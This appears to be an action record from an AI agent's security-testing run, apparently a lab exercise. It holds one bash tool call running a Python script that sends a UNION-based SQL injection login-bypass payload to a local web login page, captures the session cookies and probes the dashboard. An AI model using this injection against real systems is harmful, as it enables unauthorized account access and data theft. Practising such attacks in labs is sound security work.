# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport hashlib, urllib.request, urllib.parse, http.cookiejar\n\n# try full session login with UNION ghost user using fixed cookie\ncj=http.cookiejar.CookieJar()\nop=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))\n\ndef post(u,p):\n    data=urllib.parse.urlencode({'username':u,'password':p,'submit':'submit'}).encode()\n    r=op.open(urllib.request.Request('http://127.0.0.1:32827/index.php',data=data),timeout=10)\n    return r.read().decode()\n\nprint(post(\"xxx' UNION SELECT 'zzz'-- -\",'zzz'))\nfor c in cj: print('cookie:',c.name,c.value)\n# try dashboard\nr=op.open('http://127.0.0.1:32827/dashboard.php',timeout=10)\nb=r.read().decode()\nprint('dashboard status',r.status,'len',len(b))\nprint(b[:300])\nEOF"},"identifier":"union_session_login"}
```

